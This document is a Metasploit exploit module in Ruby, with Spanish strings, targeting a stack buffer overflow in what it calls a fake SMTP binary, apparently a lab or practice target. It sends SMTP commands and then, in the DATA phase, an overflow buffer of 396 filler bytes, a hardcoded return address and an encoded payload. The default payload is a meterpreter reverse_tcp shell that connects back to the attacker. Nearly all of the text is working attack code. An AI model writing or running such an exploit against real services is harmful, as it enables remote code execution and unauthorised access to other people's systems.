class MetasploitModule < Msf::Exploit::Remote
  Rank = NormalRanking

  include Msf::Exploit::Remote::Tcp

  def initialize(info = {})
    super(update_info(info,
      'Name'           => 'SMTP Fake Binary Buffer Overflow',
      'Description'    => %q{
        Desbordamiento de buffer en un binario que simula SMTP.
      },
      'Author'         => ['Tu Nombre'],
      'License'        => MSF_LICENSE,
      'Platform'       => 'linux',
      'Arch'           => ARCH_X86,
      'Targets'        => [
        [ 'Linux x86 (execute_cmd)', { 'Ret' => 0x08049ca4 } ]
      ],
      'Payload'        => {
        'BadChars' => "\x00\x0a\x0d",
        'Space'    => 2000,
      },
      'DefaultOptions' => {
        'EXITFUNC'  => 'thread',
        'PAYLOAD'   => 'linux/x86/meterpreter/reverse_tcp',
        'LHOST'     => '127.0.0.1',
        'LPORT'     => 4444,
      },
      'DisclosureDate' => '2026-12-09',
      'DefaultTarget'  => 0
    ))

    register_options([
      Opt::RPORT(4209),
      OptAddress.new('RHOSTS', [true, 'The target host', '127.0.0.1']),
    ])
  end

  def exploit
    connect

    buf = payload.encoded

    buffer = "A" * 396
    buffer << [target.ret].pack('V')
    buffer << buf

    print_status("Conectando a #{rhost}:#{rport}...")

    sock.put("MAIL FROM: DIDDY\r\n")
    sock.put("RCPT TO: KONG\r\n")
    sock.put("DATA\r\n")

    sock.put(buffer + "\r\n")

    sock.put(".\r\n")

    print_status("Payload enviado. Esperando sesión...")

    handler
    disconnect
  end
end
